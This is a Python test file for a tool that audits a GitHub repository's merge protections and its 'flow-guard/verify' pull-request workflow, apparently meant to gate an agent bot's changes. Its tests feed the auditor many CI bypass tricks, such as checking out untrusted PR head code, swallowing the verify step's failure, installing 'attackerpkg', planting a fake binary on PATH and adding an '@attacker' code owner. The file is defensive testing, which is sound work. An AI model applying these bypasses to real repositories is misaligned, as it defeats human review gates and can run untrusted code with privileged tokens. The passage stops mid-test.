from flow.application.services.doctor_service import (
    _workflow_checks,
    _workflow_job_contexts,
    run_doctor,
)
from flow.domain.model.config import TrustedConfig

TRUSTED = TrustedConfig(
    human_actors=("alice",),
    required_checks=("flow-guard/verify",),
    integration_id=15368,
    token_env="GITHUB_TOKEN",
)


class FakeForge:
    def __init__(self, ruleset=None, perms=None, whoami="agent-bot", workflow=None,
                 codeowners=None, labels=None, extra_workflows=None):
        self.ruleset = ruleset
        self.perms = perms
        self._whoami = whoami
        self.workflow = workflow if workflow is not None else GOOD_WORKFLOW
        self.codeowners = codeowners if codeowners is not None else GOOD_CODEOWNERS
        self.labels = labels if labels is not None else [{"name": "open"}]
        self.extra_workflows = extra_workflows or {}

    def whoami(self):
        if isinstance(self._whoami, Exception):
            raise self._whoami
        return self._whoami

    def get_token_permissions(self):
        if isinstance(self.perms, Exception):
            raise self.perms
        return self.perms

    def get_ruleset(self, branch):
        if isinstance(self.ruleset, Exception):
            raise self.ruleset
        return self.ruleset

    def get_repo_settings(self):
        return {
            "default_branch": "main",
            "allow_squash_merge": True,
            "allow_merge_commit": False,
            "allow_rebase_merge": False,
            "delete_branch_on_merge": True,
            "allow_auto_merge": False,
        }

    def get_workflow_permissions(self):
        return {
            "default_workflow_permissions": "read",
            "can_approve_pull_request_reviews": False,
        }

    def get_file_content(self, path, ref):
        if path == ".github/workflows/flow-guard-verify.yml":
            return self.workflow
        if path in self.extra_workflows:
            return self.extra_workflows[path]
        if "CODEOWNERS" in path:
            return self.codeowners
        return None

    def list_workflow_files(self, ref):
        return [".github/workflows/flow-guard-verify.yml", *self.extra_workflows]

    def list_labels(self):
        return self.labels

    def list_actions_policies(self):
        return [{
            "enforcement": "active",
            "conditions": {"workflow_path": {
                "include": [".github/workflows/flow-guard-verify.yml"], "exclude": []
            }},
            "rules": [{"type": "restrict_action_events", "parameters": {
                "allowed_events": ["pull_request_target"]
            }}],
        }]


GOOD_WORKFLOW = """name: flow-guard verify
on:
  pull_request_target:
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
          persist-credentials: false
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'
"""
GOOD_CODEOWNERS = (
    "* @alice\n/.github/workflows/** @alice\n/.github/CODEOWNERS @alice\n"
    "/.agents/** @alice\n"
)


def good_ruleset():
    return {
        "enforcement": "active",
        "target": "~DEFAULT_BRANCH",
        "rules": {
            "pull_request": {
                "required_approving_review_count": 1,
                "dismiss_stale_reviews_on_push": True,
                "require_last_push_approval": True,
                "require_code_owner_review": True,
                "required_review_thread_resolution": True,
            },
            "strict_required_status_checks_policy": True,
            "non_fast_forward": True,
            "deletion": True,
            "required_status_checks": [
                {"context": "flow-guard/verify", "integration_id": 15368}
            ],
        },
        "bypass_actors": [],
        "tag_rules": {"block_non_human": True},
    }


def test_good_configuration_passes():
    report = run_doctor(TRUSTED, FakeForge(good_ruleset(), {"metadata:read": "read"}))
    assert report.ok, report.errors


def test_required_checks_validated_across_workflows():
    trusted = TrustedConfig(
        human_actors=("alice",),
        required_checks=("flow-guard/verify", "ci-ok"),
        integration_id=15368,
        token_env="GITHUB_TOKEN",
    )
    ruleset = good_ruleset()
    ruleset["rules"]["required_status_checks"].append(
        {"context": "ci-ok", "integration_id": 15368}
    )
    ci = "name: ci\non: pull_request\njobs:\n  test:\n    runs-on: ubuntu-latest\n  ci-ok:\n    needs: [test]\n    runs-on: ubuntu-latest\n"
    report = run_doctor(
        trusted,
        FakeForge(
            ruleset,
            {"metadata:read": "read"},
            extra_workflows={".github/workflows/ci.yml": ci},
        ),
    )
    assert report.ok, report.errors

    report = run_doctor(
        trusted,
        FakeForge(ruleset, {"metadata:read": "read"}),
    )
    assert any("workflows.required_checks" in e for e in report.errors)


def test_unreadable_ruleset_fails_closed():
    report = run_doctor(TRUSTED, FakeForge(None, {"metadata:read": "read"}))
    assert not report.ok
    assert any("ruleset" in e for e in report.errors)


def test_unreadable_permissions_fails_closed():
    report = run_doctor(TRUSTED, FakeForge(good_ruleset(), None))
    assert not report.ok
    assert any("token.permissions" in e for e in report.errors)


def test_write_permission_rejected():
    report = run_doctor(TRUSTED, FakeForge(good_ruleset(), {"contents:write": "write"}))
    assert any("excessive permissions" in e for e in report.errors)


def test_agent_bypass_actor_and_missing_check_rejected():
    ruleset = good_ruleset()
    ruleset["bypass_actors"] = ["alice", "agent-bot"]
    ruleset["rules"]["required_status_checks"] = []
    report = run_doctor(TRUSTED, FakeForge(ruleset, {"metadata:read": "read"}))
    errors = " ".join(report.errors)
    assert "bypass" in errors
    assert "required checks" in errors


def test_human_bypass_actor_rejected():
    ruleset = good_ruleset()
    ruleset["bypass_actors"] = ["alice"]
    report = run_doctor(TRUSTED, FakeForge(ruleset, {"metadata:read": "read"}))
    assert any("bypass" in e for e in report.errors)


def test_whoami_failure_stops_doctor():
    report = run_doctor(TRUSTED, FakeForge(good_ruleset(), {"metadata:read": "read"}, whoami=RuntimeError("401")))
    assert not report.ok
    assert any("identity" in e for e in report.errors)


def test_missing_trusted_config_fields_are_reported():
    empty = TrustedConfig(required_checks=())
    report = run_doctor(empty, FakeForge(good_ruleset(), {"metadata:read": "read"}))
    errors = " ".join(report.errors)
    assert "config.human_actors" in errors
    assert "config.required_checks" in errors
    assert "config.integration_id" in errors
    assert "config.token_env" in errors


def test_classic_pat_write_scope_is_rejected():
    report = run_doctor(TRUSTED, FakeForge(good_ruleset(), {"repo": "write"}))
    assert any("excessive permissions" in e for e in report.errors)


def test_missing_code_owner_and_strict_checks_reported():
    ruleset = good_ruleset()
    ruleset["rules"]["pull_request"]["require_code_owner_review"] = False
    ruleset["rules"]["strict_required_status_checks_policy"] = False
    report = run_doctor(TRUSTED, FakeForge(ruleset, {"metadata:read": "read"}))
    errors = " ".join(report.errors)
    assert "ruleset.code_owner_review" in errors
    assert "ruleset.strict_status_checks" in errors


def test_missing_workflow_codeowners_and_labels_reported():
    forge = FakeForge(
        good_ruleset(), {"metadata:read": "read"},
        workflow="", codeowners="", labels=[],
    )
    report = run_doctor(
        TRUSTED, forge, expected_labels=["open", "status:in-review"]
    )
    errors = " ".join(report.errors)
    assert "workflow.readable" in errors
    assert "codeowners.readable" in errors
    assert "labels" in errors


def test_unsafe_workflow_reported():
    forge = FakeForge(
        good_ruleset(), {"metadata:read": "read"},
        workflow="on: pull_request\nrun: actions/checkout github.event.pull_request.head.sha\n",
    )
    report = run_doctor(TRUSTED, forge)
    errors = " ".join(report.errors)
    assert "workflow.trigger" in errors
    assert "workflow.no_pr_checkout" in errors
    assert "workflow.trusted_install" in errors


def test_workflow_comment_and_extra_write_scope_rejected():
    workflow = """name: flow-guard verify
on:
  pull_request_target:
permissions:
  contents: read
  checks: write
  id-token: write
jobs:
  verify:
    name: flow-guard/verify
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: pip install "flow-guard==0.1.0"
      - run: flow verify-pr
"""
    report = run_doctor(TRUSTED, FakeForge(good_ruleset(), {"metadata:read": "read"}, workflow=workflow))
    assert any("workflow.permissions" in e for e in report.errors)
    assert any("workflow.trusted_install" in e for e in report.errors)


def test_fine_grained_token_permissions_accepted_via_endpoint_probes():
    class FineGrainedForge(FakeForge):
        def get_token_permissions(self):
            return None

        def is_fine_grained_token(self):
            return True

        def probe_fine_grained_permissions(self):
            return True, "fine-grained token: repository permissions read-only"

    trusted = TrustedConfig(
        human_actors=("alice",),
        required_checks=("flow-guard/verify",),
        integration_id=15368,
        token_env="GITHUB_TOKEN",
        token_attestation="read-only",
    )
    report = run_doctor(trusted, FineGrainedForge(good_ruleset(), None))
    assert not any("token.permissions" in e for e in report.errors)
    report = run_doctor(TRUSTED, FineGrainedForge(good_ruleset(), None))
    assert any("token_attestation" in e for e in report.errors)


def test_fine_grained_token_with_write_permissions_rejected():
    class WriteFineGrainedForge(FakeForge):
        def get_token_permissions(self):
            return None

        def is_fine_grained_token(self):
            return True

        def probe_fine_grained_permissions(self):
            return False, "fine-grained token has write/admin repository permissions: push"

    report = run_doctor(TRUSTED, WriteFineGrainedForge(good_ruleset(), None))
    assert any("token.permissions" in e for e in report.errors)


def test_workflow_parser_ignores_decoy_strings_in_run_blocks():
    workflow = """name: fake
on:
  pull_request:
jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - name: flow-guard/verify
        run: |
          echo "pull_request_target:"
          echo "github.event.pull_request.base.sha"
          echo "pip install --no-deps ."
          echo "flow verify-pr"
permissions:
  contents: write
"""
    report = run_doctor(TRUSTED, FakeForge(good_ruleset(), {"metadata:read": "read"}, workflow=workflow))
    errors = " ".join(report.errors)
    assert "workflow.trigger" in errors
    assert "workflow.base_checkout" in errors
    assert "workflow.trusted_install" in errors
    assert "workflow.permissions" in errors
    assert "workflows.required_checks" in errors


def test_workflow_parser_round2_bypasses_and_valid_yaml():
    base = """on: pull_request_target
permissions:
  contents: read
  pull-requests: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'
"""
    inline = base.replace(
        "on: pull_request_target",
        "on:\n  pull_request_target:\n  pull_request: {}",
    )
    assert any(
        not ok for n, ok, _ in _workflow_checks(inline) if n == "workflow.trigger"
    )
    for line in (
        "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' || true",
        "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'; true",
        "flow verify-pr --help",
    ):
        wf = base.replace("flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'", line)
        assert any(
            not ok for n, ok, _ in _workflow_checks(wf) if n == "workflow.trusted_install"
        ), line
    coe = base.replace(
        "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'",
        "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'\n        continue-on-error: true",
    )
    assert any(
        not ok for n, ok, _ in _workflow_checks(coe) if n == "workflow.trusted_install"
    )
    job_perms = base.replace(
        "  verify:\n    name: flow-guard/verify",
        "  verify:\n    name: flow-guard/verify\n    permissions: write-all",
    )
    assert any(
        not ok for n, ok, _ in _workflow_checks(job_perms) if n == "workflow.permissions"
    )
    for label, wf in {
        "merge": base.replace(
            "      - run: python -m pip install --no-deps .",
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n"
            "          ref: ${{ github.event.pull_request.merge_commit_sha }}\n"
            "      - run: python -m pip install --no-deps .",
        ),
        "env": base.replace(
            "      - run: python -m pip install --no-deps .",
            "      - run: git checkout $PR_REF\n        env:\n"
            "          PR_REF: ${{ github.event.pull_request.head.sha }}\n"
            "      - run: python -m pip install --no-deps .",
        ),
        "fetch": base.replace(
            "      - run: python -m pip install --no-deps .",
            "      - run: git fetch origin pull/${{ github.event.pull_request.number }}/head\n"
            "      - run: python -m pip install --no-deps .",
        ),
    }.items():
        assert any(
            not ok for n, ok, _ in _workflow_checks(wf) if n == "workflow.no_pr_checkout"
        ), label
    for label, wf in {
        "on flow seq": base.replace("on: pull_request_target", "on: [pull_request_target]"),
        "on flow map": base.replace(
            "on: pull_request_target", "on: {pull_request_target: {types: [opened]}}"
        ),
        "on anchor": base.replace("on: pull_request_target", "on: &t pull_request_target"),
        "on block scalar": base.replace("on: pull_request_target", "on: >-\n  pull_request_target"),
        "quoted permissions": base.replace("permissions:", "'permissions':"),
    }.items():
        assert all(ok for _, ok, _ in _workflow_checks(wf)), label
    four_space = base.replace("    name: flow-guard/verify", "      name: flow-guard/verify")
    assert "workflow.schema" in [
        n for n, ok, _ in _workflow_checks(four_space) if not ok
    ]


def test_codeowners_extra_owner_and_team_and_ownerless_rejected():
    from flow.application.services.doctor_service import _codeowners_checks

    extra = (
        "* @alice @attacker\n/.github/workflows/** @alice\n"
        "/.github/CODEOWNERS @alice\n/.agents/** @alice\n"
    )
    assert any(not ok for _, ok, _ in _codeowners_checks(extra, ("alice",)))
    team = (
        "* @org/team\n/.github/workflows/** @alice\n"
        "/.github/CODEOWNERS @alice\n/.agents/** @alice\n"
    )
    assert any(not ok for _, ok, _ in _codeowners_checks(team, ("alice",)))
    ownerless = (
        "* @alice\n/.github/workflows/**\n"
        "/.github/CODEOWNERS @alice\n/.agents/** @alice\n"
    )
    assert any(not ok for _, ok, _ in _codeowners_checks(ownerless, ("alice",)))


def test_workflow_parser_round3_bypasses_and_valid_forms():
    base = """on: pull_request_target
permissions:
  contents: read
  pull-requests: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'
"""
    for expr in (
        "github.event.pull_request.number",
        "github.event.pull_request.html_url",
        "github.event.pull_request.url",
        "github.event.number",
    ):
        wf = base.replace(
            "      - run: python -m pip install --no-deps .",
            f"      - run: gh pr checkout ${{{{ {expr} }}}}\n"
            "      - run: python -m pip install --no-deps .",
        )
        assert any(
            not ok for n, ok, _ in _workflow_checks(wf) if n == "workflow.no_pr_checkout"
        ), expr
    job_env = base.replace(
        "    runs-on: ubuntu-latest",
        "    runs-on: ubuntu-latest\n    env:\n"
        "      PR_SHA: ${{ github.event.pull_request.head.sha }}",
    ).replace(
        "      - run: python -m pip install --no-deps .",
        "      - run: git checkout $PR_SHA\n      - run: python -m pip install --no-deps .",
    )
    assert any(
        not ok for n, ok, _ in _workflow_checks(job_env) if n == "workflow.no_pr_checkout"
    )
    top_env = (
        "env:\n  PR_SHA: ${{ github.event.pull_request.head.sha }}\n"
        + base.replace(
            "      - run: python -m pip install --no-deps .",
            "      - run: git checkout $PR_SHA\n      - run: python -m pip install --no-deps .",
        )
    )
    assert any(
        not ok for n, ok, _ in _workflow_checks(top_env) if n == "workflow.no_pr_checkout"
    )
    verify_line = "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'"
    for label, replacement in {
        "inline comment": verify_line + "\n        continue-on-error: true # comment",
        "if comment": verify_line + "\n        if: false # comment",
        "expression": verify_line + "\n        continue-on-error: ${{ true }}",
        "if expression": verify_line + "\n        if: ${{ 1 == 2 }}",
        "anchor": verify_line + "\n        continue-on-error: &ce true",
        "if block scalar": verify_line + "\n        if: >-\n          false",
        "set +e block": "      - run: |\n          set +e\n"
        "          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'\n          exit 0",
        "inline with swallow": verify_line + "\n        with: {foo: bar}\n"
        "        continue-on-error: true",
    }.items():
        wf = base.replace(verify_line, replacement)
        assert any(
            not ok for n, ok, _ in _workflow_checks(wf) if n == "workflow.trusted_install"
        ), label
    for suppression in (
        "      - run: |\n          set +o errexit\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'\n          true",
        "      - run: |\n          command set +e\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'\n          true",
        "      - run: |\n          trap 'exit 0' ERR\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'",
    ):
        wf = base.replace(verify_line, suppression)
        assert any(
            not ok for n, ok, _ in _workflow_checks(wf) if n == "workflow.trusted_install"
        ), suppression
    job_coe = base.replace(
        "    runs-on: ubuntu-latest", "    runs-on: ubuntu-latest\n    continue-on-error: true"
    )
    assert any(
        not ok for n, ok, _ in _workflow_checks(job_coe) if n == "workflow.trusted_install"
    )
    job_if = base.replace(
        "    runs-on: ubuntu-latest", "    runs-on: ubuntu-latest\n    if: false"
    )
    assert any(
        not ok for n, ok, _ in _workflow_checks(job_if) if n == "workflow.trusted_install"
    )
    for line in ("pip install flow_guard==9.9.9", "pip install Flow-Guard==9.9.9"):
        wf = base.replace(
            "      - run: python -m pip install --no-deps .",
            "      - run: python -m pip install --no-deps .\n      - run: " + line,
        )
        assert any(
            not ok for n, ok, _ in _workflow_checks(wf) if n == "workflow.trusted_install"
        ), line
    # Valid YAML forms should pass.
    for wf in (
        base.replace("on: pull_request_target", "on: pull_request_target # comment"),
        base.replace("  contents: read", "  contents: read # comment"),
        base.replace(
            "permissions:\n  contents: read\n  pull-requests: read\n  checks: write",
            "permissions: {contents: read, pull-requests: read, checks: write}",
        ),
        "on: &ev\n  pull_request_target:\n    types: [opened]\n" + base.split("\n", 1)[1],
        base.replace("on: pull_request_target", "on:\n  - pull_request_target"),
    ):
        assert all(ok for _, ok, _ in _workflow_checks(wf)), wf
    assert _workflow_job_contexts(
        base.replace("    name: flow-guard/verify", "    name: flow-guard/verify # comment")
    ) == {"flow-guard/verify"}
    nested = base.replace(
        "    name: flow-guard/verify",
        "    strategy:\n      matrix:\n        name: flow-guard/verify",
    )
    assert _workflow_job_contexts(nested) == {"verify"}


def test_workflow_parser_round4_anchors_env_and_shell_forms():
    base = """on: pull_request_target
permissions:
  contents: read
  pull-requests: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    install = "      - run: python -m pip install --no-deps ."
    anchored = [
        "env: &env\n  PR_SHA: ${{ github.event.pull_request.head.sha }}\n"
        + base.replace(install, "      - run: git checkout $PR_SHA\n" + install),
        base.replace(
            "    runs-on: ubuntu-latest",
            "    runs-on: ubuntu-latest\n    env: &env\n"
            "      PR_SHA: ${{ github.event.pull_request.head.sha }}",
        ).replace(install, "      - run: git checkout $PR_SHA\n" + install),
        base.replace(
            install,
            "      - run: git checkout $PR_SHA\n        env: &env\n"
            "          PR_SHA: ${{ github.event.pull_request.head.sha }}\n" + install,
        ),
        base.replace(
            install,
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with: &w\n"
            "          ref: ${{ github.event.pull_request.head.sha }}\n" + install,
        ),
    ]
    for wf in anchored:
        assert "workflow.no_pr_checkout" in failed(wf)
    for runline in (
        "gh pr diff $PR | git apply",
        "gh api repos/o/r/pulls/$PR --jq .head.sha | xargs git fetch origin",
    ):
        wf = base.replace(
            install,
            f"      - run: {runline}\n        env:\n"
            "          PR: ${{ github.event.pull_request.number }}\n" + install,
        )
        assert "workflow.no_pr_checkout" in failed(wf)
    for wf in (
        "on: &ev\n  pull_request_target:\n    types: [opened]\n"
        + base.split("\n", 1)[1],
        base.replace(
            "  verify:\n    name: flow-guard/verify",
            "  verify: &job\n    name: flow-guard/verify",
        ),
        base.replace(
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n"
            "          ref: ${{ github.event.pull_request.base.sha }}",
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with: &w\n"
            "          ref: ${{ github.event.pull_request.base.sha }}",
        ),
    ):
        assert failed(wf) == [], (wf, failed(wf))
    multi_line = base.replace(
        install,
        "      - run: |\n          python -m pip install --no-deps . # install\n"
        "          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' # verify",
    )
    assert "workflow.trusted_install" in failed(multi_line)
    assert "workflow.no_pr_checkout" in failed(
        base.replace(
            install,
            "      - run: gh  pr  checkout $PR\n" + install,
        )
    )
    assert "workflow.trusted_install" in failed(
        base.replace(
            install,
            "      - run: python -m pip install flowguard\n" + install,
        )
    )
    assert "workflow.schema" in failed(
        "x-events: &ev [pull_request_target]\non: *ev\n" + base.split("\n", 1)[1]
    )


def test_workflow_round4_args_shell_and_valid_forms():
    base = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    assert failed(base) == []
    # Wrong verify-pr arguments.
    for line in (
        "flow verify-pr --repo '${{ github.repository }}' --pr 1 --default-branch main",
        "flow verify-pr --repo 'o/r' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch develop",
    ):
        wf = base.replace(
            "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
            line,
        )
        assert "workflow.trusted_install" in failed(wf), line
    # Shell without errexit and exit variants.
    shell_wf = "defaults:\n  run:\n    shell: bash --noprofile --norc {0}\n" + base
    assert "workflow.shell" in failed(shell_wf)
    for exit_line in ("exit  0", "exit +0", 'exit "0"'):
        wf = base.replace(
            "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
            "      - run: |\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main\n          " + exit_line,
        )
        assert "workflow.trusted_install" in failed(wf), exit_line
    # Bracket PR head expression.
    bracket = base.replace(
        "          ref: ${{ github.event.pull_request.base.sha }}",
        "          ref: ${{ github.event.pull_request['head']['sha'] }}",
    )
    assert "workflow.no_pr_checkout" in failed(bracket)
    # Valid job inline comment and top-level read-all + job permissions.
    valid = base.replace("  verify:\n", "  verify: # verifier job\n").replace(
        "permissions:\n  contents: read\n  checks: write",
        "permissions: read-all",
    ).replace(
        "    runs-on: ubuntu-latest",
        "    permissions:\n      contents: read\n      checks: write\n    runs-on: ubuntu-latest",
    )
    assert failed(valid) == [], failed(valid)


def test_workflow_round5_suppression_variants_and_missing_top_permissions():
    base = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    verify = "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main"
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    for block in (
        "      - run: |\n          exit 0;\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        "      - run: |\n          exec true\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        "      - run: |\n          trap 'exit +0' ERR\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        "      - run: |\n          trap 'exit \"0\"' ERR\n          flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
    ):
        wf = base.replace(verify, block)
        assert "workflow.trusted_install" in failed(wf), block
    no_top = base.replace(
        "permissions:\n  contents: read\n  checks: write\n", ""
    ).replace(
        "    runs-on: ubuntu-latest",
        "    permissions:\n      contents: read\n      checks: write\n    runs-on: ubuntu-latest",
    )
    assert failed(no_top) == [], failed(no_top)


def test_workflow_round5_hardening_variants():
    base = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    install = "      - run: python -m pip install --no-deps ."
    verify = "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main"
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    # Hidden sibling keys after nested env/with.
    hidden = """      - env:
          FOO: bar
        run: gh pr checkout $PR
"""
    assert "workflow.no_pr_checkout" in failed(base.replace(install, hidden + install))
    hidden_flow = """      - env:
          FOO: bar
        run: python -m pip install flowguard
"""
    assert "workflow.trusted_install" in failed(base.replace(install, hidden_flow + install))
    # env.PR / printenv / backslash gh pr.
    top_env = base.replace(
        "permissions:", "env:\n  PR: ${{ github.event.pull_request.number }}\npermissions:"
    )
    for step in (
        "      - run: gh api repos/${{ github.repository }}/pulls/${{ env.PR }} --jq .head.sha | xargs git fetch origin\n",
        "      - run: gh api repos/${{ github.repository }}/pulls/${{ env['PR'] }} --jq .head.sha | xargs git fetch origin\n",
        "      - run: gh api repos/${{ github.repository }}/pulls/$(printenv PR) --jq .head.sha | xargs git fetch origin\n",
        "      - run: |\n          gh \\\n            pr checkout ${{ env.PR }}\n",
    ):
        assert "workflow.no_pr_checkout" in failed(top_env.replace(install, step + install)), step
    # Decoy job name / other action / non-verify checks write / arbitrary steps.
    decoy = base.replace("    name: flow-guard/verify", "    name: other-job")
    assert "workflow.job_name" in failed(decoy)
    script = "      - uses: actions/github-script@abc\n        with:\n          script: |\n            context.payload.pull_request.head.sha\n"
    assert "workflow.actions" in failed(base.replace(install, script + install))
    fake_job = """  fake:
    name: fake
    permissions:
      contents: read
      checks: write
    runs-on: ubuntu-latest
    steps:
      - run: echo fake
"""
    assert "workflow.permissions" in failed(base.replace("jobs:\n", "jobs:\n" + fake_job))
    for bad_step in (
        "      - run: python -m pip install attackerpkg\n",
        "      - run: mkdir -p bin && echo x > bin/flow && chmod +x bin/flow && echo $PWD/bin >> $GITHUB_PATH\n",
        "      - run: python -m pip install \"$PKG\"\n        env:\n          PKG: flowguard\n",
    ):
        assert "workflow.trusted_install" in failed(base.replace(install, bad_step + install)), bad_step
    # Custom shell forms.
    for prefix in (
        'defaults: {run: {shell: "bash -c \'true\' {0}"}}\n',
        "defaults:\n  run:\n    shell: bash -c 'echo -e' {0}\n",
    ):
        assert failed(prefix + base), prefix
    step_shell = base.replace(verify, "      - {name: extra, run: 'true', shell: \"bash -c 'true' {0}\"}\n" + verify)
    assert "workflow.shell" in failed(step_shell)
    # Full bracket chain and anchor aliases.
    bracket = base.replace(
        "          ref: ${{ github.event.pull_request.base.sha }}",
        "          ref: ${{ github['event']['pull_request']['head']['sha'] }}",
    )
    assert "workflow.no_pr_checkout" in failed(bracket)
    alias_run = base.replace(
        verify,
        '      - name: &cmd "git checkout ${{ github.event.pull_request.head.sha }}"\n' + verify + "\n      - run: *cmd",
    )
    assert "workflow.no_pr_checkout" in failed(alias_run)
    # Wrong verify-pr expressions.
    for line in (
        "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number * 0 + 1 }}' --default-branch main",
        "flow verify-pr --repo '${{ github.repository && \'attacker/repo\' }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
    ):
        assert "workflow.trusted_install" in failed(base.replace(verify, "      - run: " + line)), line
    # Valid jobs flow mapping and shell: line inside a script.
    jobs_flow = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs: {verify: {name: flow-guard/verify, runs-on: ubuntu-latest, steps: [{uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1, with: {ref: '${{ github.event.pull_request.base.sha }}'}}, {run: 'python -m pip install --no-deps .'}, {run: "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'"}]}}
"""
    assert failed(jobs_flow) == [], failed(jobs_flow)
    shell_in_run = base.replace(
        install,
        "      - run: |\n          shell: bash --noprofile --norc {0}\n          python -m pip install --no-deps .",
    )
    # Multi-line run steps are rejected by the strict single-line rule, but not by shell scan.
    assert "workflow.shell" not in failed(shell_in_run)


def test_workflow_round6_multiline_plain_scalar_decoy_and_flow_jobs():
    base = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    verify = "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main"
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    # Multiline plain scalar continuation.
    cont = base.replace(verify, verify + "\n          ; true")
    assert "workflow.trusted_install" in failed(cont)
    # Decoy job named flow-guard/verify while actual verifier has another name.
    decoy = base.replace("jobs:\n", """jobs:
  decoy:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
